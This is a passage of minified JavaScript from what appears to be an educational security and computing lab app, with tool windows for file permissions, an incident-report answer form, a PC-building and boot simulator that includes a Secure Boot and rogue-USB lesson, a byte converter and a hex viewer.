want."):""),s?.set("perm.mode",o.toString(8).padStart(3,"0"))},m=[[2048,"setuid","runs as the file owner"],[1024,"setgid","new files keep the folder group"],[512,"sticky","only owners may delete"]].map(([f,w,g])=>i("label.pc-s",{},i("input",{type:"checkbox",onChange:()=>{o^=f,u()}}),i("b",{},w)," "+g));e.append(i("div.pc",{},i("div.seg",{},["File","Folder"].map((f,w)=>i("button",{type:"button",class:!!w===n?"on":"",onClick:g=>{n=!!w;for(let y of g.currentTarget.parentNode.children)y.classList.toggle("on",y===g.currentTarget);u()}},f))),l,d,c,i("details",{},i("summary",{},"Special bits"),m))),u()}};var Sn={title:"Incident Report",w:560,h:560,min:[340,320],desc:"findings form",create(e,t){let o=t.lab.report,n=t.state,s=o.fields.map(d=>{let c=d.options?i("select",{ariaLabel:d.label},i("option",{value:""},"Choose…"),d.options.map(p=>i("option",{value:p},p))):i("input",{type:"text",spellcheck:!1,placeholder:d.placeholder??"",ariaLabel:d.label}),h=i("small.r-f");return{f:d,i:c,fb:h,row:i("label.r-r",{},i("b",{},d.label),d.help&&i("span.dim",{},d.help),c,h)}}),r=i("div.r-res",{role:"status"}),a=d=>d.trim().toLowerCase().replace(/\s+/g," "),l=d=>{d.preventDefault();let c=0;for(let{f:h,i:p,fb:u}of s){let m=a(p.value),f=h.accept.some(w=>/^\/.*\/$/.test(w)?new RegExp(w.slice(1,-1),"i").test(m):a(w)===m);p.classList.toggle("good",f),p.classList.toggle("bad",!f),K(u).append(f?"":m?h.wrong??"That does not match the evidence.":"Still empty."),f&&c++}K(r),c===s.length?(V("good"),r.append(i("div.r-ok",{},ae("check",22),i("div",{},i("b",{},"Report accepted"),i("p",{},o.success),o.flag&&i("code.flag",{},o.flag)))),he(r,[{opacity:0,transform:"translateY(8px)"},{opacity:1,transform:"none"}],{duration:220}),n?.set("report.ok")):(V("bad"),r.append(i("p.r-no",{},`${c} of ${s.length} correct. Check the fields marked below against the evidence.`)),e.querySelector(".bad")?.focus())};e.append(i("form.report",{onSubmit:l},i("h2",{},o.title),i("p.dim",{},o.intro),r,s.map(d=>d.row),i("button.btn.pri",{type:"submit"},"Submit report")))}};var bt=(e,t,o,n,s,r,a=1)=>{let l=oe("g",{fill:r});for(let d=e;d<e+o;d+=s)for(let c=t;c<t+n;c+=s)l.append(oe("rect",{x:d,y:c,width:a*2,height:a*2,rx:.4}));return l},pe=(e,t,o,n,s,r={})=>oe("rect",{x:e,y:t,width:o,height:n,fill:s,...r}),Ge=(e,t,o,n={})=>oe("text",{x:e,y:t,"font-family":"Inter,sans-serif","font-size":11,fill:"#cfe0d6",...n},o),Xe={cpu:{name:"Processor (CPU)",spec:"8 cores, 4.7 GHz",job:"Runs instructions. Everything else exists to feed it.",w:96,h:96,draw:()=>[pe(0,0,96,96,"#1f6a45",{rx:4}),bt(6,6,86,5,6,"#e6c66a",.9),bt(6,86,86,5,6,"#e6c66a",.9),pe(12,12,72,72,"#c9d0d3",{rx:6}),pe(17,17,62,62,"#dfe4e6",{rx:4}),Ge(48,46,"TIDE 8",{"text-anchor":"middle",fill:"#5b666c","font-weight":700,"font-size":13}),Ge(48,61,"4.7 GHz",{"text-anchor":"middle",fill:"#7b868c","font-size":9}),oe("path",{d:"M5 91l7-7v7z",fill:"#e6c66a"})]},cooler:{name:"CPU cooler",spec:"Heatsink and fan",job:"Moves heat away. Without it the CPU shuts itself down within seconds.",w:150,h:150,draw:()=>[pe(0,0,150,150,"#2b3135",{rx:10}),...Array.from({length:13},(e,t)=>pe(8+t*10.6,4,5,142,"#454e54",{rx:1})),oe("circle",{cx:75,cy:75,r:62,fill:"#14181a"}),oe("g",{class:"fan"},...Array.from({length:7},(e,t)=>oe("path",{d:"M75 75C68 50 78 24 96 20C104 34 98 58 75 75Z",fill:"#59636a",transform:`rotate(${t*51.4} 75 75)`})),oe("circle",{cx:75,cy:75,r:17,fill:"#2b3135"})),Ge(75,78,"SWELL",{"text-anchor":"middle","font-size":8,fill:"#9fb0ad"})]},ram1:{name:"Memory (RAM)",spec:"16 GB, DDR5",job:"Holds what the computer is working on right now. Forgets it all at power-off.",w:18,h:220,draw:()=>$n()},ram2:{name:"Memory (RAM)",spec:"16 GB, DDR5",job:"A matching second stick. In the right slots, two sticks work side by side.",w:18,h:220,draw:()=>$n()},ssd:{name:"NVMe SSD",spec:"1 TB storage",job:"Keeps files and the operating system when the power is off.",w:150,h:40,draw:()=>[pe(0,0,150,40,"#183a63",{rx:3}),pe(16,7,40,26,"#10161b",{rx:2}),pe(64,7,32,26,"#10161b",{rx:2}),pe(102,11,22,18,"#10161b",{rx:2}),bt(2,4,6,32,5,"#e6c66a",1),oe("circle",{cx:144,cy:20,r:5,fill:"#0a1420"}),Ge(36,23,"NAND",{"text-anchor":"middle","font-size":8})]},gpu:{name:"Graphics card (GPU)",spec:"12 GB, PCIe x16",job:"Draws the screen. Thousands of small cores doing the same sum at once.",w:380,h:92,draw:()=>[pe(0,0,14,92,"#a9b3b8"),pe(10,4,370,74,"#262c31",{rx:8}),pe(10,4,370,8,"#34e27a",{rx:4,opacity:.8}),...[95,205,315].map(e=>oe("g",{},oe("circle",{cx:e,cy:44,r:28,fill:"#12161a"}),oe("g",{class:"fan sm",style:`transform-origin:${e}px 44px`},...Array.from({length:9},(t,o)=>oe("path",{d:`M${e} 44C${e-3} 32 ${e+2} 20 ${e+10} 18C${e+12} 27 ${e+9} 37 ${e} 44Z`,fill:"#566169",transform:`rotate(${o*40} ${e} 44)`})),oe("circle",{cx:e,cy:44,r:8,fill:"#262c31"})))),bt(60,80,220,5,7,"#e6c66a",1.2),pe(58,78,224,3,"#1f6a45")]},psu:{name:"24-pin power cable",spec:"From the power supply",job:"Turns wall power into the steady low voltages every part needs.",w:34,h:150,draw:()=>[pe(0,0,34,150,"#15191c",{rx:4}),bt(6,8,24,136,11.6,"#3a4349",3),...Array.from({length:6},(e,t)=>oe("path",{d:`M34 ${14+t*24}c40 0 50 -10 90 -6`,stroke:["#d9b23a","#c4452f","#2b2b2b","#dd7d28","#2b2b2b","#5b8dd6"][t],"stroke-width":7,fill:"none","stroke-linecap":"round"}))]}};function $n(){return[pe(0,0,18,220,"#1d6b52",{rx:2}),pe(2,6,14,208,"#1d2b3f",{rx:2}),...Array.from({length:8},(e,t)=>pe(4.5,14+t*25,9,18,"#0d141f",{rx:1})),pe(0,0,18,5,"#4fc3f7",{rx:2})]}var ot={cpu:{x:292,y:112,w:96,h:96,name:"CPU socket",ok:["cpu"]},cooler:{x:265,y:85,w:150,h:150,name:"cooler mount",ok:["cooler"]},A1:{x:478,y:60,w:18,h:220,name:"memory slot A1",ok:["ram1","ram2"]},A2:{x:508,y:60,w:18,h:220,name:"memory slot A2",ok:["ram1","ram2"]},B1:{x:538,y:60,w:18,h:220,name:"memory slot B1",ok:["ram1","ram2"]},B2:{x:568,y:60,w:18,h:220,name:"memory slot B2",ok:["ram1","ram2"]},m2:{x:262,y:300,w:150,h:40,name:"M.2 slot",ok:["ssd"]},pcie:{x:90,y:382,w:380,h:92,name:"PCIe x16 slot",ok:["gpu"]},atx:{x:636,y:90,w:34,h:150,name:"24-pin power socket",ok:["psu"]}},Gs={cpu:"The CPU only fits the square socket with the lever.",cooler:"The cooler goes on top of the CPU.",ram1:"Memory sticks fit the tall narrow slots beside the CPU.",ram2:"Memory sticks fit the tall narrow slots beside the CPU.",ssd:"This drive slides into the short M.2 slot.",gpu:"The graphics card needs the long PCIe x16 slot near the bottom.",psu:"The wide 24-pin cable plugs into the right edge of the board."},Cn={title:"PC Workbench",w:940,h:620,min:[520,400],max:!1,desc:"build computer hardware",create(e,t){let o=t.state,n={},s=null,r="bench",a=[],l={order:["usb","nvme","net"],secure:!1},d=(T,D)=>a.push(setTimeout(D,ve()?Math.min(T,200):T)),c=()=>{a.forEach(clearTimeout),a=[]},h=i("div.pb-tray"),p=oe("svg",{viewBox:"0 0 720 540",class:"pb-board",role:"img","aria-label":"Motherboard"}),u=i("div.pb-info",{role:"status"}),m=i("div.pb-screen",{hidden:!0}),f=i("button.btn.pri",{type:"button",onClick:()=>z()},ae("power",16)," Power on");e.append(i("div.pb",{},h,i("div.pb-stage",{},p,m),i("div.pb-foot",{},u,f)));let w=(T,D)=>{K(u).append(T),u.classList.toggle("bad",!!D)},g=oe("g");p.append(g),g.append(pe(20,20,670,500,"#14312a",{rx:14}),pe(20,20,670,500,"none",{rx:14,stroke:"#2a5a4c","stroke-width":2})),p.prepend(oe("defs",{},oe("clipPath",{id:"pcb"},pe(22,22,666,496,"#000",{rx:12}))));let y=oe("g",{"clip-path":"url(#pcb)"});g.append(y);for(let T=0;T<46;T++){let D=40+T*53%460,Y=40+T*131%560;y.append(oe("path",{d:`M${Y} ${D}h${30+T%5*26}l12 12v${10+T%4*18}`,fill:"none",stroke:"#1d4438","stroke-width":1.4}))}for(let[T,D]of[[36,36],[674,36],[36,504],[674,504],[360,504]])g.append(oe("circle",{cx:T,cy:D,r:7,fill:"#0b1a16",stroke:"#c9a94f","stroke-width":3}));g.append(pe(32,60,52,190,"#8f9aa0",{rx:4}),...[70,108,146,184,220].map(T=>pe(38,T,40,26,"#3c464c",{rx:2})),pe(120,70,100,46,"#2f3a40",{rx:5}),pe(120,124,46,110,"#2f3a40",{rx:5}),pe(540,390,100,84,"#2f3a40",{rx:6}),Ge(590,436,"CHIPSET",{"text-anchor":"middle","font-size":10,fill:"#90a5a0"}),oe("circle",{cx:200,cy:280,r:18,fill:"#d3d9db",stroke:"#8f9aa0","stroke-width":2}),Ge(200,284,"CR2032",{"text-anchor":"middle","font-size":7,fill:"#59646a"}),Ge(590,506,"HARBOUR X8",{"text-anchor":"middle","font-size":12,"font-weight":700,fill:"#5d8a7c"}));let b={},C=oe("g");["CPU","DRAM","VGA","BOOT"].forEach((T,D)=>{b[T]=oe("circle",{cx:640,cy:282+D*18,r:4.5,fill:"#223a33"}),C.append(b[T],Ge(628,286+D*18,T,{"text-anchor":"end","font-size":9}))});let H={},A=oe("g");for(let[T,D]of Object.entries(ot)){let Y={cpu:()=>[pe(0,0,96,96,"#0c1512",{rx:4,stroke:"#87969b","stroke-width":4}),bt(10,10,78,78,7,"#c9a94f",.8)],cooler:()=>[[4,4],[146,4],[4,146],[146,146]].map(([te,B])=>oe("circle",{cx:te,cy:B,r:5,fill:"#0b1a16",stroke:"#a9b3b8","stroke-width":2})),m2:()=>[pe(0,0,150,40,"#0f231d",{rx:3,stroke:"#3b6a5b","stroke-dasharray":"4 3"}),pe(-8,3,10,34,"#0a0d0c",{rx:1}),Ge(75,24,"M.2",{"text-anchor":"middle",fill:"#6f9c8c"})],pcie:()=>[pe(48,72,240,14,"#0a0d0c",{rx:2,stroke:"#a9b3b8","stroke-width":1}),Ge(168,64,"PCIe x16",{"text-anchor":"middle",fill:"#6f9c8c"})],atx:()=>[pe(0,0,34,150,"#e8ece9",{rx:3}),bt(6,8,24,136,11.6,"#7d8a86",3)]}[T]??(()=>[pe(0,0,18,220,T[1]==="2"?"#0f1c2b":"#22292d",{rx:2,stroke:"#7e8b90","stroke-width":1.4}),oe("path",{d:"M9 12v196",stroke:"#c9a94f","stroke-width":2,"stroke-dasharray":"2 3"}),Ge(9,236,T,{"text-anchor":"middle","font-size":9})]),J=oe("g",{class:"pb-sock",transform:`translate(${D.x} ${D.y})`,"data-s":T,tabindex:0,role:"button","aria-label":D.name,onClick:()=>R(T),onKeydown:te=>{(te.key==="Enter"||te.key===" ")&&(te.preventDefault(),R(T))}},...Y(),pe(-6,-6,D.w+12,D.h+12,"transparent",{class:"pb-hit",rx:6}));H[T]=J}for(let T of["cooler","cpu","A1","A2","B1","B2","m2","pcie","atx"])p.append(H[T]);p.append(C,A);let P=T=>Object.keys(n).find(D=>n[D]===T),_=(T,D=1)=>{let Y=Xe[T],J=T==="psu"?60:0;return oe("svg",{viewBox:`0 0 ${Y.w+J} ${Y.h}`,width:(Y.w+J)*D,height:Y.h*D},...Y.draw())},G=()=>{K(h).append(i("h3",{},"Parts"));let T=Object.keys(Xe).filter(D=>!P(D));for(let D of T){let Y=Xe[D],J=Math.min(64/(Y.w+(D==="psu"?60:0)),52/Y.h),te=i("button.pb-part",{type:"button",class:s===D?"held":"","data-part":D,onPointerdown:B=>O(D,B),onClick:()=>{s=s===D?null:D,G(),j(),w(s?`${Y.name} picked up. Click the place on the board where it goes, or drag it there.`:"Put down.")}},i("span.pb-pic",{},_(D,J)),i("span",{},i("b",{},Y.name),i("small",{},Y.spec)));h.append(te)}T.length||h.append(i("p.dim",{},"Every part is fitted. Try the power button."))},j=(T=s)=>{for(let[D,Y]of Object.entries(H))Y.classList.toggle("fits",!!T&&ot[D].ok.includes(T)&&!n[D])},O=(T,D)=>{if(r!=="bench")return;let Y=null,J=null,te=p.getScreenCTM().a;$e(D,{threshold:5,start:()=>{Y=i("div.pb-ghost",{},_(T,te)),document.body.append(Y),j(T),w(Xe[T].job)},move:(B,Z,ee)=>{let re=Xe[T];Y.style.transform=`translate(${ee.clientX-re.w*te/2}px,${ee.clientY-re.h*te/2}px) rotate(-2deg)`;let se=S(ee.clientX,ee.clientY,T);se!==J&&(H[J]?.classList.remove("over"),J=se,H[J]?.classList.add("over"))},end:(B,Z)=>{Y?.remove(),H[J]?.classList.remove("over"),j(null),Z&&(s=null,J?v(T,J):(w("Dropped outside the board. It went back to the tray."),G()))}})},S=(T,D,Y)=>{let J=p.getScreenCTM(),te=(T-J.e)/J.a,B=(D-J.f)/J.d,Z=null,ee=1e9;for(let[re,se]of Object.entries(ot)){if(re==="cooler"&&Y!=="cooler"||re==="cpu"&&Y==="cooler")continue;let ye=Math.max(se.x-te,0,te-se.x-se.w),qe=Math.max(se.y-B,0,B-se.y-se.h),Fe=Math.hypot(ye,qe)+(ot[re].ok.includes(Y)?0:6)+Math.abs(te-se.x-se.w/2)*.05;Math.hypot(ye,qe)<26&&Fe<ee&&(ee=Fe,Z=re)}return Z},R=T=>{if(r==="bench"){if(s){let D=s;s=null,D==="cooler"&&T==="cpu"&&(T="cooler"),v(D,T),j(null),G();return}n[T]?k(T):w(`This is the ${ot[T].name}. Pick up a part first.`)}},v=(T,D)=>{if(!ot[D].ok.includes(T)){V("bad"),w(`That does not fit the ${ot[D].name}. ${Gs[T]}`,!0),I(H[D]),G();return}if(n[D]){V("bad"),w(`The ${ot[D].name} is already in use.`,!0),G();return}if(T==="cpu"&&n.cooler){V("bad"),w("Take the cooler off first.",!0),G();return}if(T==="cooler"&&!n.cpu){V("bad"),w("There is no CPU under it yet. Fit the CPU first, then the cooler.",!0),o?.set("pc.cooler-early"),G();return}n[D]=T,V("snap");let Y={A1:" It works, but the board manual says to fill A2 and B2 first.",B1:" It works, but the board manual says to fill A2 and B2 first."}[D]??"";w(`${Xe[T].name} fitted. ${Xe[T].job}${Y}`),q(D),G(),M()},k=T=>{T==="cpu"&&n.cooler&&(T="cooler");let D=n[T];delete n[T],V("close"),w(`${Xe[D].name} removed.`),q(),G(),M()},I=T=>he(T,[{translate:"0"},{translate:"-5px"},{translate:"5px"},{translate:"-3px"},{translate:"0"}],{duration:260}),q=T=>{K(A);for(let D of["cpu","cooler","A1","A2","B1","B2","m2","pcie","atx"]){let Y=n[D];if(!Y)continue;let J=ot[D],te=oe("g",{class:"pb-inst","data-in":D,style:"cursor:pointer",onClick:()=>R(D)},oe("title",{},`${Xe[Y].name}. Click to remove.`),...Xe[Y].draw());A.append(oe("g",{transform:`translate(${J.x} ${J.y})`},te)),D===T&&(te.style.transformOrigin=`${J.w/2}px ${J.h/2}px`,he(te,[{transform:"translateY(-26px) scale(1.12)",opacity:.5},{transform:"none",opacity:1}],{duration:260}))}},M=()=>{let T=Object.values(n);o?.set("pc.cpu",T.includes("cpu")),o?.set("pc.cooler",T.includes("cooler")),o?.set("pc.dual",!!n.A2&&!!n.B2),o?.set("pc.rest",!!n.m2&&!!n.pcie&&!!n.atx)},$=(T,D)=>{b[T].setAttribute("fill",D??"#223a33"),b[T].style.filter=D?`drop-shadow(0 0 5px ${D})`:""},E=()=>{c();for(let T of Object.keys(b))$(T);p.classList.remove("on"),r="bench",K(f).append(ae("power",16)," Power on"),m.hidden=!0},W=(T,D,Y)=>{$(T,"#ff5a4a"),Y&&V(Y),w(D,!0),o?.set("pc.fault",T)};function z(){if(r!=="bench"){E(),w("Powered off.");return}if(!n.atx){V("tick"),w("Nothing happens. No lights, no fans. The board has no power, so check the 24-pin cable.",!0),o?.set("pc.nopower");return}r="on",K(f).append(ae("power",16)," Power off"),p.classList.add("on"),V("fan"),w("Power good. The firmware starts and tests each part in turn. This is POST, the power-on self-test."),$("CPU","#ffc14d"),d(700,()=>{if(!n.cpu)return W("CPU","The CPU light stays red. No processor, so nothing can run, not even the self-test.","beep");if($("CPU","#34e27a"),!n.cooler){d(900,()=>{V("bad"),w("91 °C... 104 °C... The CPU has no cooler, so it switched itself off to avoid damage.",!0),o?.set("pc.overheat"),d(1200,E)});return}$("DRAM","#ffc14d"),d(700,()=>{if(!["A1","A2","B1","B2"].filter(D=>n[D]).length)return W("DRAM","Three beeps and a red DRAM light. The board cannot find any memory.","beep3");$("DRAM","#34e27a"),$("VGA","#ffc14d"),d(600,()=>{if(!n.pcie)return W("VGA","The VGA light is red. The computer may be running, but it has no graphics card to draw a picture.","beep");$("VGA","#34e27a"),$("BOOT","#ffc14d"),d(500,()=>{V("beep"),o?.set("pc.post"),x()})})})})}let U=(T,...D)=>{m.hidden=!1,m.className="pb-screen "+T,K(m).append(...D)};function x(){let T=!0,D=i("button.btn.sm",{type:"button",onClick:()=>{T=!1,c(),N()}},"Enter setup");U("fw",i("div.fw-logo",{},"HARBOUR X8"),i("p",{},`Memory: ${32/(n.A2&&n.B2||["A1","A2","B1","B2"].filter(J=>n[J]).length===2?1:2)} GB${n.A2&&n.B2?", dual channel":", single channel (slower)"}`),i("p.dim",{},"Press Del or F2 to enter firmware setup"),D),D.focus();let Y=J=>{(J.key==="Delete"||J.key==="F2")&&T&&(J.preventDefault(),T=!1,c(),N())};m.onkeydown=Y,m.tabIndex=-1,d(5200,()=>T&&F())}function N(){o?.set("pc.setup");let T={usb:"USB: FOUND-IN-CAR-PARK",nvme:"NVMe: TIDE SSD 1TB",net:"Network boot (PXE)"},D=i("ol.fw-order"),Y=()=>{K(D).append(...l.order.map((te,B)=>{let Z=re=>{let se=B+re;se<0||se>2||([l.order[B],l.order[se]]=[l.order[se],l.order[B]],V("tick"),Y(),D.children[se].querySelector("button")?.focus())},ee=i("li",{onPointerdown:re=>{if(re.target.closest("button"))return;let se=ee.offsetHeight+6,ye=B;$e(re,{start:()=>ee.classList.add("dragging"),move:(qe,Fe)=>{ee.style.transform=`translateY(${Fe}px)`,ye=Math.max(0,Math.min(2,Math.round(B+Fe/se)))},end:(qe,Fe)=>{ee.classList.remove("dragging"),ee.style.transform="",Fe&&ye!==B&&(l.order.splice(ye,0,l.order.splice(B,1)[0]),V("snap"),Y())}})}},i("span.grip",{ariaHidden:"true"},ae("grid",14)),i("b",{},B+1),i("span",{},T[te]),i("button.ib",{type:"button",ariaLabel:`Move ${T[te]} up`,disabled:!B,onClick:()=>Z(-1)},ae("up",14)));return ee}))};Y();let J=i("button.sw",{type:"button",role:"switch",ariaChecked:String(l.secure),class:l.secure?"on":"",onClick:()=>{l.secure=!l.secure,J.classList.toggle("on",l.secure),J.setAttribute("aria-checked",l.secure),V("tick")}},i("i"));U("fw setup",i("h3",{},"Firmware setup (UEFI)"),i("div.fw-cols",{},i("div",{},i("h4",{},"Boot order"),i("p.dim",{},"The firmware tries these from the top. Drag to change the order."),D),i("div",{},i("h4",{},"Secure Boot"),i("div.fw-sb",{},J,i("p.dim",{},"When on, the firmware only starts boot loaders with a trusted signature.")),i("h4",{},"This computer"),i("p.dim",{},`CPU TIDE 8, 32 GB RAM, ${n.m2?"1 TB NVMe":"no drive found"}`))),i("div.fw-foot",{},i("button.btn.pri",{type:"button",onClick:()=>{o?.set("pc.secure",l.secure),o?.set("pc.first",l.order[0]),F()}},"Save and exit")))}function F(){if(l.order.find(te=>te==="usb"?!0:te==="nvme"?n.m2:!1)==="usb"){if(l.secure){V("bad"),U("fw",i("div.fw-logo",{},"Secure Boot violation"),i("p",{},"The boot loader on the USB stick is not signed by anyone this computer trusts, so the firmware refused to run it."),i("button.btn.sm",{type:"button",onClick:N},"Back to setup")),o?.set("pc.blocked"),$("BOOT","#ff5a4a");return}V("rabbit"),$("BOOT","#ff5a4a"),U("usb",i("pre",{},`  Hello, human who plugs in USB sticks from the car park.

  I am the first thing on your boot list, so your computer
  ran me before your operating system, your antivirus
  and your password screen.

  Today I am only a lesson. Next time I might not be.

  Hint: firmware setup, boot order, Secure Boot.`),i("button.btn.sm",{type:"button",onClick:N},"Restart into setup")),o?.set("pc.usbboot");return}if(!n.m2){U("fw",i("div.fw-logo",{},"No bootable device"),i("p",{},"The firmware found no drive with an operating system. Is the SSD fitted?")),$("BOOT","#ff5a4a"),w("The BOOT light is red. There is nowhere to load an operating system from.",!0);return}$("BOOT","#34e27a");let D=[["Firmware","UEFI finds the EFI partition on the SSD and checks the boot loader signature."],["Boot loader","A small program that knows how to find the operating system and load its kernel into RAM."],["Kernel","The core of the operating system. It takes control of the CPU, memory and devices."],["Drivers and services","The kernel starts the first process, which starts everything else: network, sound, updates."],["Login","A process draws the login screen and waits for you."]],Y=D.map(([te,B])=>i("li",{},i("i"),i("div",{},i("b",{},te),i("p",{},B)))),J=i("div");U("boot",i("h3",{},l.secure?"Starting. Secure Boot is on.":"Starting. Secure Boot is off."),i("ol.boot-l",{},Y),J),Y.forEach((te,B)=>{d(500+B*1250,()=>{te.classList.add("now"),Y[B-1]?.classList.replace("now","ok"),V("tick")})}),d(500+D.length*1250,()=>{Y.at(-1).classList.replace("now","ok"),V("good");let te=l.secure&&l.order[0]==="nvme";J.append(i("div.boot-ok",{},i("span.avatar",{},"M"),i("b",{},"Welcome, Mira"),te?i("p",{},"Built, configured and booted by you."):i("p",{},l.secure?"":"It boots, but Secure Boot is still off. Power off, and go back into setup."))),o?.set("pc.booted",te)})}return G(),w("Drag a part from the left onto the board. You can also click a part, then click where it goes. Click a fitted part to take it out."),{close:c}}};var Ks=["NUL","SOH","STX","ETX","EOT","ENQ","ACK","BEL","BS","TAB","LF (new line)","VT","FF","CR (return)"],Hn={title:"Byte Workbench",w:620,h:470,min:[340,320],desc:"binary hex ascii bits convert",create(e,t){let o=0,n=t.state,s=i("div.bw-r"),r=i("div.bw-eq"),a=i("div.bw-o"),l=i("div.bw-word"),d=[],c=(g,y)=>{o=g&255,m(y),n?.set("bits.value",o)},h=(g,y,b,C,H)=>{let A=i("input",{value:"",maxLength:H,spellcheck:!1,ariaLabel:g,onInput:()=>{let P=C(A.value);P!=null&&P>=0&&P<256&&c(P,y)}});return A.dataset.k=y,i("label",{},i("small",{},g),A)},p=[h("Decimal","dec",null,g=>/^\d+$/.test(g)?+g:null,3),h("Hexadecimal","hex",null,g=>/^[0-9a-f]{1,2}$/i.test(g)?parseInt(g,16):null,2),h("Letter (ASCII)","chr",null,g=>g.length?g.charCodeAt(g.length-1):null,2)],u=i("div.bw-s");a.append(...p,u);let m=g=>{K(s).append(...[7,6,5,4,3,2,1,0].map(H=>i("button.bw-b",{type:"button",class:o>>H&1?"on":"",role:"switch",ariaChecked:String(!!(o>>H&1)),ariaLabel:`Bit worth ${2**H}`,onClick:A=>{V("tick"),n?.inc("bits.flips"),c(o^1<<H),s.children[7-H].focus()}},i("small",{},2**H),i("i",{},o>>H&1))));let y=[7,6,5,4,3,2,1,0].filter(H=>o>>H&1).map(H=>2**H);K(r).append(y.length?`${y.join(" + ")} = ${o}`:"All bits off = 0");let b=o.toString(16).toUpperCase().padStart(2,"0"),C={dec:String(o),hex:b,chr:o>32&&o<127?String.fromCharCode(o):""};for(let H of p){let A=H.querySelector("input");A.dataset.k!==g&&(A.value=C[A.dataset.k]),A.placeholder=A.dataset.k==="chr"?o===32?"space":Ks[o]??(o>126?"none":"control"):""}K(u).append(i("span",{},i("small",{},"Binary"),i("code",{},o.toString(2).padStart(8,"0").replace(/(....)/,"$1 "))),i("span",{},i("small",{},"As two hex digits"),i("code",{},`${o.toString(2).padStart(8,"0").slice(0,4)}=${b[0]}  ${o.toString(2).padStart(8,"0").slice(4)}=${b[1]}`)),i("span",{},i("small",{},"If the first bit means minus"),i("code",{},o>127?o-256:o)))},f=()=>{o>31&&o<127&&(d.push(o),w(),V("snap"))},w=()=>{K(l).append(i("span.dim",{},"Your text:"),d.length?d.map((g,y)=>i("button.bw-c",{type:"button",title:"Remove",onClick:()=>{d.splice(y,1),w()}},i("b",{},String.fromCharCode(g)),i("small",{},g.toString(16).toUpperCase()))):i("span.dim",{},"empty")),n?.set("bits.text",String.fromCharCode(...d))};e.append(i("div.bw",{},i("p.dim",{},"One byte is eight switches. Click them, or type in any box."),s,r,a,i("div.bw-add",{},i("button.btn.sm",{type:"button",onClick:f},"Add this letter"),l))),c(0),w()}};Ne();var Ys=[["4D 5A","MZ","Windows program (.exe, .dll)"],["7F 45 4C 46",".ELF","Linux program"],["25 50 44 46","%PDF","PDF document"],["FF D8 FF","...","JPEG picture"],["89 50 4E 47",".PNG","PNG picture"],["47 49 46 38","GIF8","GIF picture"],["50 4B 03 04","PK..","ZIP archive. Also .docx and .xlsx"],["1F 8B","..","gzip archive"]],Qt=(e,t=2)=>e.toString(16).toUpperCase().padStart(t,"0"),An={title:"Hex Viewer",w:900,h:540,min:[420,280],desc:"bytes binary magic signature",create(e,t){let o=t.machine,n=t.state,s={name:o.user,...o.users[o.user]},r=new Uint8Array,a=null,l=0,d=0,c=0,h=16,p=22,u=o.flagged??=new Set,m=i("div.hx-files"),f=i("div.hx-pane",{tabIndex:0,role:"grid",ariaLabel:"Bytes"}),w=i("div.hx-rows"),g=i("div"),y=i("div.hx-insp"),b=i("div.hx-bar");f.dataset.focus="",f.append(g,w);let C=i("input.hx-q",{placeholder:"Find text, or hex like 4D 5A",spellcheck:!1,ariaLabel:"Find",onKeydown:M=>{M.stopPropagation(),M.key==="Enter"&&O()}}),H=i("input.hx-go",{placeholder:"Go to offset, like 1A0",spellcheck:!1,ariaLabel:"Go to offset",onKeydown:M=>{if(M.stopPropagation(),M.key==="Enter"){let $=parseInt(H.value.replace(/^0x/i,""),16);$>=0&&$<r.length?(G($,$),j($),n?.set("hex.goto")):V("bad")}}}),A=i("details.hx-sig",{},i("summary",{},"File signature table"),i("table",{},Ys.map(([M,$,E])=>i("tr",{},i("td",{},i("code",{},M)),i("td",{},i("code",{},$)),i("td",{},E)))));e.append(i("div.hx",{},i("div.hx-l",{},m,A),i("div.hx-c",{},i("div.hx-tools",{},C,H),i("div.hx-head",{},i("span",{},"Offset"),i("span",{},[...Array(16).keys()].map(M=>Qt(M)).join(" ")),i("span",{},"Text")),f,b),y));let P=()=>{K(m).append(i("h3",{},de(o.hexDir??o.home)));try{for(let[M,$]of o.vfs.list(o.hexDir??o.home,s))if($.t==="f"){let E=(o.hexDir??o.home)+"/"+M;m.append(i("button.f-pl",{type:"button",class:E===a?"on":"",onClick:()=>_(E)},ht(M,$,20),i("span",{},M),u.has(E)?i("i.hx-fl",{title:"Marked as suspicious"},"!"):""))}}catch{}},_=M=>{try{let $=o.vfs.get(M,{who:s});o.vfs.read(M,s),r=Ye($),a=M,l=d=0,f.scrollTop=0,n?.note("read",M),n?.set("hex.open",de(M)),g.style.height=Math.ceil(r.length/h)*p+"px",t.setTitle?.(`${de(M)} - Hex Viewer`),P(),S()}catch($){t.desk.notify("Cannot open the file",$.message,{icon:"hex",kind:"bad"})}},G=(M,$)=>{l=M,d=$,S();let E=Math.min(l,d),W=Math.abs(d-l)+1;n?.set("hex.sel",`${de(a)}:${E}+${W}`),E===0&&W>=2&&n?.set("hex.head:"+de(a))},j=M=>{let $=Math.floor(M/h)*p;($<f.scrollTop||$>f.scrollTop+f.clientHeight-p*2)&&(f.scrollTop=Math.max(0,$-p*3)),S()},O=()=>{let M=C.value.trim();if(!M)return;let $=/^([0-9a-f]{2}\s?)+$/i.test(M)&&!/^[a-z]+$/i.test(M)?M.replace(/\s/g,"").match(/../g).map(z=>parseInt(z,16)):[...new TextEncoder().encode(M)],E=z=>z>64&&z<91?z+32:z,W=Math.max(l,d)+1;for(let z=0;z<r.length;z++){let U=(W+z)%r.length;if($.every((x,N)=>E(r[U+N])===E(x))){G(U,U+$.length-1),j(U),n?.set("hex.found",M.toLowerCase());return}}V("bad"),K(b).append(`"${M}" is not in this file`)},S=()=>{let M=Math.ceil(f.clientHeight/p)+2,$=Math.floor(f.scrollTop/p),E=Math.min(l,d),W=Math.max(l,d);w.style.transform=`translateY(${$*p}px)`,K(w);for(let z=$;z<Math.min($+M,Math.ceil(r.length/h));z++){let U=i("span.hx-h"),x=i("span.hx-t");for(let N=0;N<h;N++){let F=z*h+N;if(F>=r.length){U.append(i("i",{},"  "));continue}let T=r[F],D=(F>=E&&F<=W?"s ":"")+(T===0?"zero":T>31&&T<127?"asc":"");U.append(i("i",{class:D,"data-o":F},Qt(T))),x.append(i("i",{class:D,"data-o":F},T>31&&T<127?String.fromCharCode(T):"·"))}w.append(i("div.hx-row",{},i("span.hx-o",{},Qt(z*h,8)),U,x))}R(E,W)},R=(M,$)=>{let E=new DataView(r.buffer,r.byteOffset,r.byteLength),W=r.length-M,z=a?[["Offset",`0x${Qt(M,4)}  (${M})`],["Selected",`${$-M+1} byte${$>M?"s":""}`],["Binary",r[M].toString(2).padStart(8,"0")],["Number, 1 byte",r[M]],["2 bytes, little-endian",W>1?E.getUint16(M,!0):"-"],["4 bytes, little-endian",W>3?E.getUint32(M,!0).toLocaleString("en"):"-"],["4 